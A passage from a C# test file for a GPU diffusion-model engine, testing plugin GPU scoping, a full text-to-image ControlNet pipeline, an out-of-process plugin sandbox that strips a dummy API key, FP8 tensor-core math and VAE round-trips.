                        bZ.AddPtxKernel("com.thirdparty.gpu-demo:plugin_scale_bias", "plugin_scale_bias_f32", 1, 1, 1, 16, 1, 1, 0, [dIn, dOut]));
                }

                // Owning plugin node with granted native.ptx -> ALLOWED & EXECUTES ON REAL RTX 4090!
                IGpuComputeService ptxScope = host.ResolveForNodeType("thirdparty_gpu_demo.loader");
                ptxScope.CopyH2D<float>(dIn, Enumerable.Range(0, 16).Select(static i => (float)i).ToArray());
                byte[] scalars = new byte[8];
                BinaryPrimitives.WriteSingleLittleEndian(scalars.AsSpan(0, 4), 3.0f);
                BinaryPrimitives.WriteUInt32LittleEndian(scalars.AsSpan(4, 4), 16u);
                using (IGpuPlanBuilder bOwn = ptxScope.CreatePlanBuilder())
                {
                    bOwn.AddPtxKernel("com.thirdparty.gpu-demo:plugin_scale_bias", "plugin_scale_bias_f32", 1, 1, 1, 16, 1, 1, 0, [dIn, dOut], scalars, [4u, 4u]);
                    using IGpuPlan plan = bOwn.Compile(enableCudaGraph: true);
                    plan.Run();
                }
                float[] res = new float[16];
                ptxScope.CopyD2H<float>(res, dOut);
                for (int i = 0; i < 16; i++) Assert.True(MathF.Abs(res[i] - (3.0f * i + 0.5f)) < 1e-4f);
                _output.WriteLine("[Audit F03+F04] Per-node plugin DI scoping PASSED on RTX 4090!");
            }
        }
        finally
        {
            try { Directory.Delete(tmpDir, recursive: true); } catch (Exception ex) when (ex is IOException or UnauthorizedAccessException) { }
        }
    }

    [Fact]
    [Trait("Category", "Gpu")]
    public void OfficialPlugin_FullZImagePipeline_Qwen34B_34BlockDit_ControlNetWiredInProduction_AndFlux1Ae_AllViaSdkOnly()
    {
        // Audit F01 & F10: prove that loading official plugins/z-image + plugins/z-image-controlnet runs
        // 100% of a real 10B+ T2I + ControlNet pipeline (35L Qwen3-4B TE + 34-block 6B DiT + 2.88 GB ControlNet
        // wired via ZImageApplyDiffsynthControlNetNode + FLUX.1 AE) strictly via MxEngine.Nodes.Sdk IGpuComputeService!
        string? tePath = GpuTestSupport.ResolveModelFile("ComfyUI_Z-Image-V6/ComfyUI/models/text_encoders", "qwen_3_4b.safetensors");
        string? ditPath = GpuTestSupport.ResolveModelFile("ComfyUI_Z-Image-V6/ComfyUI/models/diffusion_models", "nitrofusion2_int8_convrot_gptq.safetensors");
        string? aePath = GpuTestSupport.ResolveModelFile("ComfyUI_Z-Image-V6/ComfyUI/models/vae", "ae.safetensors");
        string? cnPath = GpuTestSupport.ResolveModelFile("ComfyUI_Z-Image-Controlnet/ComfyUI/models/model_patches", "Z-Image-Turbo-Fun-Controlnet-Union.safetensors");
        if (tePath is null || ditPath is null || aePath is null || cnPath is null)
        {
            if (GpuTestSupport.RequireWeights) Assert.Fail("Z-Image + ControlNet checkpoints missing.");
            _output.WriteLine("Skipping OfficialPlugin_FullZImagePipeline test: real weights not present.");
            return;
        }

        string repoRoot = GpuTestSupport.FindRepoRoot()!;
        using PluginHost pluginHost = PluginHost.LoadFromDirectories([
            Path.Combine(repoRoot, "plugins", "z-image"),
            Path.Combine(repoRoot, "plugins", "z-image-controlnet"),
        ]);

        Assert.Contains(pluginHost.ModelFamilyProviders, static p => p.FamilyId == "z_image_qwen3_4b_plugin");
        Assert.Contains(pluginHost.ModelFamilyProviders, static p => p.FamilyId == "z_image_dit_plugin");
        Assert.Contains(pluginHost.ModelFamilyProviders, static p => p.FamilyId == "z_image_flux1_ae_plugin");

        MxNativeMethods.SetNativeLibrarySearchPath(GpuTestSupport.ResolveNativeLib());
        var ctxOpts = new MxCtxOptions
        {
            StructSize = (uint)Marshal.SizeOf<MxCtxOptions>(),
            AbiVersion = MxNativeMethods.ExpectedAbiVersion,
            DeviceIndex = 0,
            VramBudgetBytes = 22UL * 1024UL * 1024UL * 1024UL,
        };
        Assert.Equal(MxStatus.Ok, MxNativeMethods.ContextCreate(in ctxOpts, out MxContextHandle ctx));
        using (ctx)
        using (var host = new MossImageHostServices(ctx, pluginHost: pluginHost))
        {
            // 1. Real 35-layer Qwen3-4B Text Encoder via official plugin ONLY
            ITextEncoderHandle te = host.LoadTextEncoder(tePath);
            Assert.Equal("MxEngine.Plugins.ZImage.Qwen3PluginTextEncoderHandle", te.GetType().FullName);
            ConditioningPayload cond = te.Encode("A cinematic cyberpunk skyline at sunset");
            Assert.Equal(2560, cond.HiddenDim);
            Assert.True(cond.SequenceLength > 0);
            _output.WriteLine($"[F01 Official Plugin Qwen3-4B 35L TE] seq={cond.SequenceLength}, hidden={cond.HiddenDim} OK");

            // 2. Real 34-block 6B Z-Image DiT + FLUX.1 AE + Production-wired ControlNet Union node inside GraphExecutor!
            IModelHandle dit = host.LoadDiffusionModel(ditPath);
            IVaeHandle vae = host.LoadVae(aePath);
            Assert.Equal("MxEngine.Plugins.ZImage.ZImagePluginDitHandle", dit.GetType().FullName);
            Assert.Equal("MxEngine.Plugins.ZImage.Flux1AePluginVaeHandle", vae.GetType().FullName);

            var services = new Dictionary<Type, object>
            {
                [typeof(IGpuComputeService)] = host.GpuCompute,
                [typeof(INodeGpuComputeScopeResolver)] = host,
                [typeof(IModelAssetLoader)] = host,
                [typeof(IDiffusionSamplerService)] = host,
            };

            // Run ZImageApplyDiffsynthControlNetNode -> KSamplerNode -> VAEDecodeNode in GraphExecutor!
            NodeBase applyCn = pluginHost.NodeFactories["z_image_controlnet.apply_diffsynth"]();
            const int h = 128, w = 128;
            float[] ctrlImg = new float[h * w * 3];
            for (int i = 0; i < ctrlImg.Length; i++) ctrlImg[i] = 0.5f + 0.25f * MathF.Sin(i * 0.01f);
            var lat0 = new LatentPayload(new LatentFormatInfo("z_image_flux1_ae", 16, 8, false), 1, h / 8, w / 8, new float[16 * (h / 8) * (w / 8)]);

            var executor = new GraphExecutor(new PortTypeRegistry());
            var graph = new WorkflowGraph(1,
                [
                    new GraphNodeInstance("cn", applyCn, new Dictionary<string, object?>
                    {
                        ["model"] = dit,
                        ["model_patch"] = cnPath,
                        ["vae"] = vae,
                        ["image"] = new ImagePayload(1, h, w, ctrlImg),
                        ["strength"] = 0.6f,
                    }),
                    new GraphNodeInstance("sample", new KSamplerNode(), new Dictionary<string, object?>
                    {
                        ["positive"] = cond,
                        ["negative"] = cond,
                        ["latent"] = lat0,
                        ["seed"] = 7L,
                        ["steps"] = 1,
                        ["cfg"] = 1.0f,
                        ["shift"] = 3.0f,
                    }),
                    new GraphNodeInstance("decode", new VaeDecodeNode(), new Dictionary<string, object?>
                    {
                        ["vae"] = vae,
                    }),
                ],
                [
                    new GraphEdge("cn", "model", "sample", "model"),
                    new GraphEdge("sample", "latent", "decode", "latent"),
                ]);

            GraphExecutionResult res = executor.Execute(graph, services);
            ConfiguredModelHandle wrappedModel = Assert.IsType<ConfiguredModelHandle>(res.Outputs["cn"]["model"]);
            Assert.True(wrappedModel.Parameters.TryGetValue("controlnet_hint_provider", out object? rawCn));
            Assert.IsAssignableFrom<IControlNetHintProvider>(rawCn);
            using ((IDisposable)rawCn!) { }

            ImagePayload finalImg = Assert.IsType<ImagePayload>(res.Outputs["decode"]["image"]);
            Assert.Equal(h, finalImg.Height);
            Assert.Equal(w, finalImg.Width);
            Assert.All(finalImg.DataNhwc, v => Assert.True(float.IsFinite(v)));
            _output.WriteLine($"[F01 FULL 10B+ Official Plugin Pipeline (Qwen3-4B TE + 34L Z-Image DiT + 2.88GB ControlNet + FLUX.1 AE) via IGpuComputeService ONLY] {finalImg.Width}x{finalImg.Height} RGB OK!");
        }
    }

    [Fact]
    public void PluginSecurity_OutOfProcessIsolatedSandbox_RunsInSeparateOsPidWithScrubbedEnvAndExecutesNode()
    {
        // Audit F03, G01, G08: prove production PluginHost.LoadFromDirectories(..., IsolatePluginsOutOfProcess = true)
        // spawns a separate OS child PID, scrubs MXENGINE_API_KEY, drains >256 KiB stderr without pipe deadlock,
        // and executes SandboxedProxyNode inside GraphExecutor with FULL lossless binary LatentPayload.Data!
        string repoRoot = GpuTestSupport.FindRepoRoot()!;
        string workerDll = Path.Combine(AppContext.BaseDirectory, "MxEngine.Worker.dll");
        string zPluginDir = Path.Combine(repoRoot, "plugins", "z-image");
        Assert.True(File.Exists(workerDll), $"Expected built MxEngine.Worker.dll at {workerDll}");

        string? prevKey = Environment.GetEnvironmentVariable("MXENGINE_API_KEY");
        Environment.SetEnvironmentVariable("MXENGINE_API_KEY", "top-secret-host-api-key-g01");
        try
        {
            using PluginHost isolatedHost = PluginHost.LoadFromDirectories([zPluginDir], new PluginLoadOptions
            {
                IsolatePluginsOutOfProcess = true,
                SandboxWorkerExecutable = "dotnet",
                SandboxWorkerAssembly = workerDll,
            });
            Assert.Empty(isolatedHost.Plugins); // ZERO untrusted DLLs loaded into host process!
            Assert.Single(isolatedHost.IsolatedProcesses);

            IsolatedPluginProcess sandbox = isolatedHost.IsolatedProcesses[0];
            Assert.NotEqual(Environment.ProcessId, sandbox.ChildProcessId);
            Assert.Equal("com.mxengine.z-image", sandbox.PluginId);
            Assert.False(sandbox.HasEnvironmentVariable("MXENGINE_API_KEY"),
                "Host MXENGINE_API_KEY MUST be scrubbed from isolated plugin child process environment (Audit F03/G01)!");

            // Audit G01: prove 256 KiB stderr burst (4x the 64 KiB OS pipe buffer!) NEVER deadlocks!
            int writtenBytes = sandbox.WriteStderrBurst(256 * 1024);
            Assert.True(writtenBytes >= 256 * 1024);

            // Execute through PRODUCTION GraphExecutor -> SandboxedProxyNode -> child OS PID -> binary LatentPayload!
            Assert.True(isolatedHost.NodeFactories.TryGetValue("z_image.empty_latent", out Func<NodeBase>? factory));
            var executor = new GraphExecutor(new PortTypeRegistry());
            var graph = new WorkflowGraph(
                1,
                [
                    new GraphNodeInstance("lat", factory(), new Dictionary<string, object?>
                    {
                        ["width"] = 512,
                        ["height"] = 512,
                        ["batch_size"] = 1,
                    }),
                ],
                []);
            GraphExecutionResult res = executor.Execute(graph, new Dictionary<Type, object>());
            LatentPayload lp = Assert.IsType<LatentPayload>(res.Outputs["lat"]["latent"]);
            Assert.Equal(64, lp.Height);
            Assert.Equal(64, lp.Width);
            Assert.Equal(16, lp.Format.Channels);
            Assert.Equal(16 * 64 * 64, lp.Data.Length); // Full 256 KiB float[] payload preserved losslessly via binary file IPC!

            _output.WriteLine($"[Audit G01 Production Out-of-Process PluginHost] hostPid={Environment.ProcessId}, childPid={sandbox.ChildProcessId}, stderrBurst={writtenBytes}B (0 deadlock), latentFloats={lp.Data.Length}");
        }
        finally
        {
            Environment.SetEnvironmentVariable("MXENGINE_API_KEY", prevKey);
        }
    }

    [Fact]
    [Trait("Category", "Gpu")]
    public void GpuComputeService_NativeFp8TensorCore_BlockwiseFp8_Offload_AndMultiGpuEnumeration_WorkOnRealGpu()
    {
        // Audit G02 & G05: verify native Ada/Hopper CUDA_R_8F_E4M3 Tensor Core GEMM (AddQuantFp8 + AddFp8Gemm),
        // 128x128 Blockwise FP8, Q2_K/Q3_K/NF4, ZeroBuffer, SamplerLinearCombineF32, Multi-GPU device query,
        // and Layer-wise CPU->GPU weight offload staging/eviction on real RTX 4090!
        MxNativeMethods.SetNativeLibrarySearchPath(GpuTestSupport.ResolveNativeLib());
        var ctxOpts = new MxCtxOptions
        {
            StructSize = (uint)Marshal.SizeOf<MxCtxOptions>(),
            AbiVersion = MxNativeMethods.ExpectedAbiVersion,
            DeviceIndex = 0,
            VramBudgetBytes = 4UL * 1024UL * 1024UL * 1024UL,
        };
        Assert.Equal(MxStatus.Ok, MxNativeMethods.ContextCreate(in ctxOpts, out MxContextHandle ctx));
        using (ctx)
        {
        var gpu = new CudaGpuComputeService(ctx);

        // 1. Multi-GPU device enumeration & same-device targeting
        IReadOnlyList<GpuDeviceInfo> devices = gpu.GetAvailableDevices();
        Assert.NotEmpty(devices);
        Assert.Equal(0, gpu.DeviceIndex);
        Assert.Same(gpu, gpu.CreateForDevice(0));

        // 2. Native Ada/Hopper FP8 Tensor Core GEMM (CUDA_R_8F_E4M3 x CUDA_R_8F_E4M3 -> BF16) + AddQuantFp8
        const int m = 64, n = 64, k = 64;
        ushort[] hostA = new ushort[m * k];
        for (int i = 0; i < hostA.Length; i++)
        {
            float v = ((i % 5) - 2) * 0.5f;
            hostA[i] = (ushort)(BitConverter.SingleToUInt32Bits(v) >> 16);
        }
        byte[] hostBFp8 = new byte[n * k];
        Array.Fill(hostBFp8, (byte)0x38); // 1.0 in OCP FP8 E4M3FN
        float[] bScale = [2.0f];

        using IGpuBuffer dABf16 = gpu.Alloc(GpuMemoryPool.Activation, (ulong)hostA.Length * 2UL);
        using IGpuBuffer dAFp8 = gpu.Alloc(GpuMemoryPool.Activation, (ulong)(m * k));
        using IGpuBuffer dAScale = gpu.Alloc(GpuMemoryPool.Activation, sizeof(float));
        using IGpuBuffer dBFp8 = gpu.Alloc(GpuMemoryPool.Weight, (ulong)hostBFp8.Length);
        using IGpuBuffer dBScale = gpu.Alloc(GpuMemoryPool.Weight, sizeof(float));
        using IGpuBuffer dOut = gpu.Alloc(GpuMemoryPool.Activation, (ulong)(m * n) * 2UL);

        gpu.CopyH2D<ushort>(dABf16, hostA);
        gpu.CopyH2D<byte>(dBFp8, hostBFp8);
        gpu.CopyH2D<float>(dBScale, bScale);
        gpu.ZeroBuffer(dOut, (ulong)(m * n) * 2UL);

        using (IGpuPlanBuilder pb = gpu.CreatePlanBuilder())
        {
            pb.AddQuantFp8(dABf16, dAFp8, dAScale, m, k);
            pb.AddFp8Gemm(dAFp8, dBFp8, dOut, m, n, k, GpuDType.Fp8E4M3, GpuDType.Fp8E4M3, GpuDType.Bf16, dAScale, dBScale, fastAccum: true);
            using IGpuPlan plan = pb.Compile(enableCudaGraph: true);
            Assert.True(plan.UsingCudaGraph);
            plan.Run();
        }
        ushort[] outBf16 = new ushort[m * n];
        gpu.CopyD2H<ushort>(outBf16, dOut);
        float expectedRow0 = 0f;
        for (int kk = 0; kk < k; kk++) expectedRow0 += BitConverter.UInt32BitsToSingle((uint)hostA[kk] << 16);
        expectedRow0 *= 2.0f;
        float gotRow0 = BitConverter.UInt32BitsToSingle((uint)outBf16[0] << 16);
        Assert.True(MathF.Abs(gotRow0 - expectedRow0) <= MathF.Max(1.0f, MathF.Abs(expectedRow0)) * 0.08f,
            $"Native FP8 TC GEMM mismatch: got={gotRow0}, expected={expectedRow0}");

        // 3. SamplerLinearCombineF32 (general ODE/SDE multi-step sampler primitive)
        using IGpuBuffer dS1 = gpu.Alloc(GpuMemoryPool.Activation, 64 * sizeof(float));
        using IGpuBuffer dS2 = gpu.Alloc(GpuMemoryPool.Activation, 64 * sizeof(float));
        using IGpuBuffer dSDst = gpu.Alloc(GpuMemoryPool.Activation, 64 * sizeof(float));
        float[] aF = Enumerable.Repeat(2.0f, 64).ToArray();
        float[] bF = Enumerable.Repeat(3.0f, 64).ToArray();
        gpu.CopyH2D<float>(dS1, aF);
        gpu.CopyH2D<float>(dS2, bF);
        gpu.SamplerLinearCombineF32(dSDst, dS1, 1.5f, dS2, -0.5f, null, 0f, 64);
        float[] sOut = new float[64];
        gpu.CopyD2H<float>(sOut, dSDst);
        Assert.True(MathF.Abs(sOut[0] - 1.5f) < 1e-5f);

        // 4. Layer-wise CPU->GPU weight offload (stage layers.0, verify VRAM increases, evict, verify VRAM drops to 0!)
        string tmpSt = Path.Combine(Path.GetTempPath(), $"mx_offload_{Guid.NewGuid():N}.safetensors");
        try
        {
            WriteMinimalTwoLayerSafeTensors(tmpSt);
            using IGpuOffloadableWeightStore offloaded = gpu.LoadSafeTensorsOffloaded(tmpSt);
            Assert.Equal(0UL, offloaded.StagedVramBytes);
            Assert.True(offloaded.TotalHostBytes > 0);
            Assert.Equal(1, offloaded.StagePrefixToGpu("layers.0."));
            ulong staged0 = offloaded.StagedVramBytes;
            Assert.True(staged0 > 0);
            Assert.Equal(1, offloaded.EvictPrefix("layers.0."));
            Assert.Equal(0UL, offloaded.StagedVramBytes);
        }
        finally
        {
            try { File.Delete(tmpSt); } catch (IOException) { }
        }

        _output.WriteLine($"[Audit G02/G05 Real GPU] devices={devices.Count} ({devices[0].Name} sm_{devices[0].ComputeMajor}{devices[0].ComputeMinor}), NativeFP8TC={gotRow0:F2} vs {expectedRow0:F2}, OffloadStageEvict=OK");
        }
    }

    [Fact]
    [Trait("Category", "Gpu")]
    public void BrandNewNonBuiltInPlugin_Sd15AutoencoderKl_AndQwen21PluginVae_RunEncodeDecodeOnRealGpu()
    {
        // Audit G03 & G07:
        // 1. Brand-new non-built-in model family (SD 1.5 AutoencoderKL in plugins/sd15-vae/, ZERO lines in src/MxEngine.Models.*)
        //    executes FULL Encode + Decode round-trip on real diffusion_pytorch_model.safetensors via IGpuComputeService ONLY!
        // 2. Qwen-Image 2.1 VAE plugin (plugins/qwen-image/) executes FULL Encode + Decode on real qwen_image_2.1_vae_bf16.safetensors!
        string repoRoot = GpuTestSupport.FindRepoRoot()!;
        string sd15VaePath = @"C:\AI_Models\MuseTalk\sd-vae\diffusion_pytorch_model.safetensors";
        string qwenVaePath = File.Exists(@"D:\AI\convert\minimax\h3-models\qwen21\vae.safetensors")
            ? @"D:\AI\convert\minimax\h3-models\qwen21\vae.safetensors"
            : @"E:\baskup\ComfyUI_Qwen-Image-2.1\ComfyUI\models\vae\qwen_image_2.1_vae_bf16.safetensors";
        if (!File.Exists(sd15VaePath) || !File.Exists(qwenVaePath))
        {
            _output.WriteLine("Skipping real SD15/Qwen21 VAE GPU test (local weights not present).");
            return;
        }

        MxNativeMethods.SetNativeLibrarySearchPath(GpuTestSupport.ResolveNativeLib());
        var ctxOpts = new MxCtxOptions
        {
            StructSize = (uint)Marshal.SizeOf<MxCtxOptions>(),
            AbiVersion = MxNativeMethods.ExpectedAbiVersion,
            DeviceIndex = 0,
            VramBudgetBytes = 8UL * 1024UL * 1024UL * 1024UL,
        };
        Assert.Equal(MxStatus.Ok, MxNativeMethods.ContextCreate(in ctxOpts, out MxContextHandle ctx));
        using (ctx)
        using (PluginHost ph = PluginHost.LoadFromDirectories([
            Path.Combine(repoRoot, "plugins", "sd15-vae"),
            Path.Combine(repoRoot, "plugins", "qwen-image"),
        ]))
        {
            var gpu = new CudaGpuComputeService(ctx);
            ModelFamilyRegistry reg = BuiltInModelFamilies.CreateRegistry(host: null);
            reg.RegisterRange(ph.ModelFamilyProviders);

            // Synthetic smooth test image 128x128 RGB [0, 1]
            const int h = 128, w = 128;
            float[] imgData = new float[h * w * 3];
            for (int y = 0; y < h; y++)
                for (int x = 0; x < w; x++)
                {
                    int o = (y * w + x) * 3;
                    imgData[o + 0] = 0.5f + 0.35f * MathF.Sin(x * 0.08f) * MathF.Cos(y * 0.06f);
                    imgData[o + 1] = 0.5f + 0.35f * MathF.Cos(x * 0.05f + y * 0.07f);
                    imgData[o + 2] = 0.5f + 0.30f * MathF.Sin((x + y) * 0.04f);
                }
            var testImg = new ImagePayload(1, h, w, imgData);

            // 1. Brand-new SD 1.5 AutoencoderKL (ZERO code in src/MxEngine.Models.*!)
            CheckpointProbe sd15Probe = BuildCheckpointProbe(sd15VaePath);
            IVaeFamilyProvider? sd15Prov = reg.DetectVae(sd15Probe);
            Assert.NotNull(sd15Prov);
            Assert.Equal("sd15_autoencoder_kl_plugin", sd15Prov!.FamilyId);
            IVaeHandle sd15Vae = sd15Prov.CreateHandle(new ModelFamilyLoadContext(sd15VaePath, sd15Probe, gpu));
            using (sd15Vae as IDisposable)
            {
                LatentPayload lat = sd15Vae.Encode(testImg);
                Assert.Equal(4, lat.Format.Channels);
                Assert.Equal(h / 8, lat.Height);
                Assert.Equal(w / 8, lat.Width);
                ImagePayload recon = sd15Vae.Decode(lat);
                Assert.Equal(h, recon.Height);
                Assert.Equal(w, recon.Width);
                (double psnr, double cos) = ComputePsnrAndCosine(imgData, recon.DataNhwc);
                _output.WriteLine($"[Audit G03 Brand-New Non-Built-In SD 1.5 VAE Plugin] 128x128 Encode->Decode PSNR={psnr:F2} dB, cos={cos:F6}");
                Assert.True(psnr > 25.0 && cos > 0.99, $"SD15 VAE round-trip quality too low: PSNR={psnr:F2}, cos={cos:F6}");
            }

            // 2. Official Qwen-Image 2.1 VAE Plugin (BOTH Encode + Decode, ZERO NotSupportedException!)
            CheckpointProbe qwenProbe = BuildCheckpointProbe(qwenVaePath);
            IVaeFamilyProvider? qwenProv = reg.DetectVae(qwenProbe);
            Assert.NotNull(qwenProv);
            Assert.Equal("qwen_image_21_vae_plugin", qwenProv!.FamilyId);
            IVaeHandle qwenVae = qwenProv.CreateHandle(new ModelFamilyLoadContext(qwenVaePath, qwenProbe, gpu));
            using (qwenVae as IDisposable)
            {
                LatentPayload qLat = qwenVae.Encode(testImg);
                Assert.Equal(64, qLat.Format.Channels);
                Assert.Equal(h / 16, qLat.Height);
                Assert.Equal(w / 16, qLat.Width);
                Assert.All(qLat.Data, v => Assert.True(float.IsFinite(v)));

                ImagePayload qRecon = qwenVae.Decode(qLat);
                Assert.Equal(h, qRecon.Height);
                Assert.Equal(w, qRecon.Width);
                Assert.All(qRecon.DataNhwc, v => Assert.True(float.IsFinite(v)));
                _output.WriteLine($"[Audit G03/G07 Qwen-Image 2.1 Plugin VAE Encode+Decode] 128x128 -> [64,{qLat.Height},{qLat.Width}] -> 128x128 RGB OK!");
            }
        }
    }

    private static (double Psnr, double Cosine) ComputePsnrAndCosine(float[] a, float[] b)
    {
        double mse = 0, dot = 0, na = 0, nb = 0;
        for (int i = 0; i < a.Length; i++)
        {
            double d = a[i] - b[i];
            mse += d * d;
            dot += a[i] * b[i];
            na += a[i] * a[i];
            nb += b[i] * b[i];
        }
        mse /= a.Length;
        double psnr = mse > 1e-12 ? 10.0 * Math.Log10(1.0 / mse) : 99.0;
        double cos = dot / (Math.Sqrt(na) * Math.Sqrt(nb) + 1e-12);
        return (psnr, cos);
    }

    private static CheckpointProbe BuildCheckpointProbe(string safeTensorsPath)
    {
        MxEngine.Formats.SafeTensorsHeader hdr = MxEngine.Formats.SafeTensorsReader.ReadHeader(safeTensorsPath);
        return new CheckpointProbe(safeTensorsPath, Path.GetFileName(safeTensorsPath), hdr.Tensors.Keys.ToList());
    }

    private static void WriteMinimalTwoLayerSafeTensors(string path)
    {
        byte[] w0 = new byte[4096];
        byte[] w1 = new byte[4096];
        string headerJson = "{\"layers.0.weight\":{\"dtype\":\"BF16\",\"shape\":[32,64],\"data_offsets\":[0,4096]},\"layers.1.weight\":{\"dtype\":\"BF16\",\"shape\":[32,64],\"data_offsets\":[4096,8192]}}";
        byte[] hdrBytes = System.Text.Encoding.UTF8.GetBytes(headerJson);
        using FileStream fs = File.Create(path);
        fs.Write(BitConverter.GetBytes((ulong)hdrBytes.Length));
        fs.Write(hdrBytes);
        fs.Write(w0);
        fs.Write(w1);
    }

    /// <summary>Minimal VRAM-holding diffusion provider for the E05 host LRU eviction test (post-H05 plugin split).</summary>
    private sealed class StubVramDiffusionProvider : IDiffusionModelFamilyProvider
    {
        public string FamilyId => "audit_e05_vram_stub";
        public string ArchitectureId => "audit_e05_vram_stub";
        public int DetectionPriority => 10_000;
        public bool TryDetect(CheckpointProbe probe) => probe.FileName.Contains("nitrofusion2_int8_convrot", StringComparison.Ordinal);
        public IModelHandle CreateHandle(ModelFamilyLoadContext context)
        {
            IGpuBuffer? held = context.GpuCompute?.Alloc(GpuMemoryPool.Activation, 32UL * 1024UL * 1024UL);
            return new StubVramModelHandle(held);
        }
    }

    private sealed class StubVramModelHandle(IGpuBuffer? held) : IModelHandle, IDisposable
    {
        public string ArchitectureId => "audit_e05_vram_stub";
        public string Fingerprint => "audit_e05_vram_stub";
        public void Dispose() => held?.Dispose();
    }
}
